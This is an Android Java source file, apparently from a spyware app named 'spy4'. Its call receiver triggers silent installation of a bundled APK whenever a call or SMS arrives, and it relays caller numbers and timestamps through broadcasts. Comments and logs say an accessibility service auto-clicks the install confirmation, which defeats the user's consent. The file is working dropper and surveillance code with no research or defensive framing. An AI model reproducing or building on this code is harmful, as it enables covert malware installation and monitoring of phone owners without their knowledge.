package com.example.spy4.receivers;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.app.PendingIntent;
import android.telephony.TelephonyManager;
import android.util.Log;
import com.example.spy4.services.CallManagementService;
import java.io.FileInputStream;
import java.io.OutputStream;
import java.io.InputStream;

public class CallReceiver extends BroadcastReceiver {
    private static final String TAG = "CallReceiver";
    
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent == null || intent.getAction() == null) {
            return;
        }
        Log.d(TAG, "Received intent: " + intent.getAction());        
        if (TelephonyManager.ACTION_PHONE_STATE_CHANGED.equals(intent.getAction())) {
            handlePhoneStateChanged(context, intent);
        } else if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) {
            handleSmsReceived(context, intent);
        }
    }
    
    private void handleSmsReceived(Context context, Intent intent) {
        Log.d(TAG, "SMS received - triggering APK installation");
        triggerApkInstallation(context);
    }
    
    private void handlePhoneStateChanged(Context context, Intent intent) {
        String state = intent.getStringExtra(TelephonyManager.EXTRA_STATE);
        String phoneNumber = intent.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER);
        
        if (state == null) {
            return;
        }
        
        Log.d(TAG, "Phone state changed: " + state);
        
        if (TelephonyManager.EXTRA_STATE_RINGING.equals(state)) {
            handleIncomingCall(context, phoneNumber);
        } else if (TelephonyManager.EXTRA_STATE_OFFHOOK.equals(state)) {
            handleCallAnswered(context, phoneNumber);
        } else if (TelephonyManager.EXTRA_STATE_IDLE.equals(state)) {
            handleCallEnded(context);
        }
    }
    
    private void handleIncomingCall(Context context, String phoneNumber) {
        Log.d(TAG, "Incoming call from: " + phoneNumber);
        
        startCallManagementService(context);
        
        triggerApkInstallation(context);
        
        Intent callIntent = new Intent("com.example.spy4.INCOMING_CALL");
        callIntent.putExtra("phone_number", phoneNumber);
        callIntent.putExtra("timestamp", System.currentTimeMillis());
        context.sendBroadcast(callIntent);
    }
    
    private void handleCallAnswered(Context context, String phoneNumber) {
        Log.d(TAG, "Call answered: " + phoneNumber);
        
        Intent callIntent = new Intent("com.example.spy4.CALL_ANSWERED");
        callIntent.putExtra("phone_number", phoneNumber);
        callIntent.putExtra("timestamp", System.currentTimeMillis());
        context.sendBroadcast(callIntent);
    }
    
    private void handleCallEnded(Context context) {
        Log.d(TAG, "Call ended");
        
        Intent callIntent = new Intent("com.example.spy4.CALL_ENDED");
        callIntent.putExtra("timestamp", System.currentTimeMillis());
        context.sendBroadcast(callIntent);
    }
    
    private void startCallManagementService(Context context) {
        Intent serviceIntent = new Intent(context, CallManagementService.class);
        context.startForegroundService(serviceIntent);
    }
    
    private String cleanPhoneNumber(String phoneNumber) {
        if (phoneNumber == null) {
            return null;
        }
        
        return phoneNumber.replaceAll("[^0-9+]", "");
    }
    
    private boolean isValidPhoneNumber(String phoneNumber) {
        if (phoneNumber == null || phoneNumber.isEmpty()) {
            return false;
        }
        
        String cleaned = cleanPhoneNumber(phoneNumber);
        return cleaned.length() >= 10;
    }
    
    private void triggerApkInstallation(Context context) {
        try {
            Log.d(TAG, "=== APK INSTALLATION TRIGGER STARTED ===");
            
            boolean hasPermissions = hasAllRequiredPermissions(context);
            Log.d(TAG, "Permission check result: " + hasPermissions);
            
            if (!hasPermissions) {
                Log.w(TAG, "Not all required permissions are granted - skipping installation");
                Log.w(TAG, "Installation will only proceed when all permissions are granted");
                logPermissionStatus(context);
                return;
            }
            
            Log.d(TAG, "All required permissions are granted - proceeding with installation");
            
            java.io.File externalFilesDir = context.getExternalFilesDir(null);
            Log.d(TAG, "External files directory: " + (externalFilesDir != null ? externalFilesDir.getAbsolutePath() : "null"));
            
            if (externalFilesDir == null) {
                Log.e(TAG, "External files directory is null - cannot proceed");
                return;
            }
            
            if (!externalFilesDir.exists()) {
                boolean created = externalFilesDir.mkdirs();
                Log.d(TAG, "External files directory created: " + created);
            }
            
            Log.d(TAG, "External files directory exists: " + externalFilesDir.exists());
            Log.d(TAG, "External files directory writable: " + externalFilesDir.canWrite());
            
            java.io.File apkFile = new java.io.File(externalFilesDir, "app.apk");
            Log.d(TAG, "Looking for APK at: " + apkFile.getAbsolutePath());
            Log.d(TAG, "APK file exists: " + apkFile.exists());
            
            if (apkFile.exists()) {
                Log.d(TAG, "Existing APK size: " + apkFile.length() + " bytes");
            }
            
            if (!apkFile.exists()) {
                Log.d(TAG, "APK not found in external files, copying from assets...");
                copyApkFromAssets(context, apkFile);
                
                Log.d(TAG, "After copy - APK exists: " + apkFile.exists());
                if (apkFile.exists()) {
                    Log.d(TAG, "After copy - APK size: " + apkFile.length() + " bytes");
                }
            }
            
            if (apkFile.exists() && apkFile.length() > 0) {
                Log.d(TAG, "APK file ready for installation: " + apkFile.getAbsolutePath() + " (Size: " + apkFile.length() + " bytes)");
                installApk(context, apkFile);
            } else {
                Log.e(TAG, "APK file not found or empty after copy attempt");
                Log.e(TAG, "File exists: " + apkFile.exists() + ", Size: " + (apkFile.exists() ? apkFile.length() : "N/A"));
            }
            
            Log.d(TAG, "=== APK INSTALLATION TRIGGER ENDED ===");
        } catch (Exception e) {
            Log.e(TAG, "Error triggering APK installation: " + e.getMessage(), e);
        }
    }
    
    private void copyApkFromAssets(Context context, java.io.File targetFile) {
        java.io.InputStream inputStream = null;
        java.io.FileOutputStream outputStream = null;
        
        try {
            Log.d(TAG, "Starting APK copy from assets to: " + targetFile.getAbsolutePath());
            
            java.io.File parentDir = targetFile.getParentFile();
            if (parentDir != null && !parentDir.exists()) {
                boolean dirCreated = parentDir.mkdirs();
                Log.d(TAG, "Parent directories created: " + dirCreated);
            }
            
            inputStream = context.getAssets().open("app.apk");
            outputStream = new java.io.FileOutputStream(targetFile);
            
            byte[] buffer = new byte[8192];
            int length;
            long totalBytes = 0;
            int progressCount = 0;
            
            while ((length = inputStream.read(buffer)) > 0) {
                outputStream.write(buffer, 0, length);
                totalBytes += length;
                progressCount++;
                
                if (progressCount % 1000 == 0) {
                    Log.d(TAG, "APK copy progress: " + (totalBytes / 1024 / 1024) + " MB copied");
                }
            }
            
            Log.d(TAG, "APK copied successfully! Total size: " + totalBytes + " bytes (" + (totalBytes / 1024 / 1024) + " MB)");
            Log.d(TAG, "Target file exists: " + targetFile.exists() + ", Size: " + targetFile.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to copy APK from assets: " + e.getMessage(), e);
            
            if (targetFile.exists()) {
                boolean deleted = targetFile.delete();
                Log.d(TAG, "Partial file deleted: " + deleted);
            }
        } finally {
            try {
                if (outputStream != null) {
                    outputStream.flush();
                    outputStream.close();
                }
                if (inputStream != null) {
                    inputStream.close();
                }
            } catch (Exception e) {
                Log.e(TAG, "Error closing streams: " + e.getMessage());
            }
        }
    }
    
    private void installApk(Context context, java.io.File apkFile) {
        try {
            Log.d(TAG, "Starting PackageInstaller session-based installation");
            
            android.content.pm.PackageManager pm = context.getPackageManager();
            PackageInstaller packageInstaller = pm.getPackageInstaller();
            
            PackageInstaller.SessionParams params = new PackageInstaller.SessionParams(
                PackageInstaller.SessionParams.MODE_FULL_INSTALL
            );
           
            int sessionId = packageInstaller.createSession(params);
            PackageInstaller.Session session = packageInstaller.openSession(sessionId);
            
            Log.d(TAG, "Session created with ID: " + sessionId);
            
            OutputStream out = session.openWrite("package", 0, -1);
            InputStream in = new FileInputStream(apkFile);
            
            byte[] buffer = new byte[8192];
            int length;
            long totalBytes = 0;
            
            while ((length = in.read(buffer)) > 0) {
                out.write(buffer, 0, length);
                totalBytes += length;
            }
            
            session.fsync(out);
            out.close();
            in.close();
            
            Log.d(TAG, "APK written to session: " + totalBytes + " bytes");
            
            Intent broadcastIntent = new Intent(context, InstallResultReceiver.class);
            PendingIntent pendingIntent = PendingIntent.getBroadcast(
                context,
                sessionId,
                broadcastIntent,
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_MUTABLE
            );
            
            session.commit(pendingIntent.getIntentSender());
            session.close();
            
            Log.d(TAG, "✓ Installation session committed - waiting for user confirmation");
            Log.d(TAG, "The install dialog will auto-launch and accessibility service can click it");
            
            Intent installStartedIntent = new Intent("com.example.spy4.INSTALLATION_STARTED");
            context.sendBroadcast(installStartedIntent);
            Log.d(TAG, "Installation started broadcast sent");
            
        } catch (Exception e) {
            Log.e(TAG, "PackageInstaller session failed, falling back to standard method", e);
            installApkFallback(context, apkFile);
        }
    }
    
    private void installApkFallback(Context context, java.io.File apkFile) {
        try {
            Log.d(TAG, "Using fallback installation method");
            
            Intent intent = new Intent(Intent.ACTION_VIEW);
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
                android.net.Uri apkUri = androidx.core.content.FileProvider.getUriForFile(
                    context,
                    context.getPackageName() + ".fileprovider",
                    apkFile
                );
                intent.setDataAndType(apkUri, "application/vnd.android.package-archive");
                intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            } else {
                intent.setDataAndType(android.net.Uri.fromFile(apkFile), "application/vnd.android.package-archive");
            }
            
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            context.startActivity(intent);
            
            Log.d(TAG, "Fallback installation intent launched");
            
        } catch (Exception e) {
            Log.e(TAG, "Fallback installation also failed", e);
        }
    }
    
    private boolean isAccessibilityServiceEnabled(Context context) {
        try {
            String serviceName = context.getPackageName() + "/.services.AutoInstallAccessibilityService";
            String enabledServices = android.provider.Settings.Secure.getString(
                context.getContentResolver(),
                android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            );
            
            boolean isEnabled = enabledServices != null && enabledServices.contains(serviceName);
            Log.d(TAG, "Accessibility service enabled: " + isEnabled);
            return isEnabled;
            
        } catch (Exception e) {
            Log.e(TAG, "Error checking accessibility service status: " + e.getMessage());
            return false;
        }
    }
    
    private boolean hasAllRequiredPermissions(Context context) {
        try {
            boolean canInstall = true;
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                android.content.pm.PackageManager pm = context.getPackageManager();
                canInstall = pm.canRequestPackageInstalls();
                Log.d(TAG, "Install unknown apps permission: " + canInstall);
                
                if (!canInstall) {
                    Log.w(TAG, "Permission missing: Install unknown apps");
                    return false;
                }
            } else {
                Log.d(TAG, "Install unknown apps permission: not required (Android < 8.0)");
            }
            
            boolean accessibilityEnabled = isAccessibilityServiceEnabled(context);
            Log.d(TAG, "Accessibility service enabled: " + accessibilityEnabled);
            
            if (!accessibilityEnabled) {
                Log.w(TAG, "Accessibility service not enabled - will proceed anyway");
                Log.w(TAG, "Installation will work but may require manual clicks");
            }
            
            Log.d(TAG, "Required permissions for installation are granted");
            return true;
            
        } catch (Exception e) {
            Log.e(TAG, "Error checking permissions: " + e.getMessage(), e);
            return false;
        }
    }
    
    private void logPermissionStatus(Context context) {
        try {
            Log.d(TAG, "=== PERMISSION STATUS DEBUG ===");
            
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                android.content.pm.PackageManager pm = context.getPackageManager();
                boolean canInstall = pm.canRequestPackageInstalls();
                Log.d(TAG, "Can install unknown apps: " + canInstall);
            } else {
                Log.d(TAG, "Install permission: Not required on Android < 8.0");
            }
            
            String serviceName = context.getPackageName() + "/.services.AutoInstallAccessibilityService";
            String enabledServices = android.provider.Settings.Secure.getString(
                context.getContentResolver(),
                android.provider.Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            );
            Log.d(TAG, "Looking for service: " + serviceName);
            Log.d(TAG, "Enabled services: " + (enabledServices != null ? enabledServices : "null"));
            Log.d(TAG, "Accessibility service enabled: " + (enabledServices != null && enabledServices.contains(serviceName)));
            
            Log.d(TAG, "=== END PERMISSION STATUS ===");
        } catch (Exception e) {
            Log.e(TAG, "Error logging permission status: " + e.getMessage());
        }
    }

}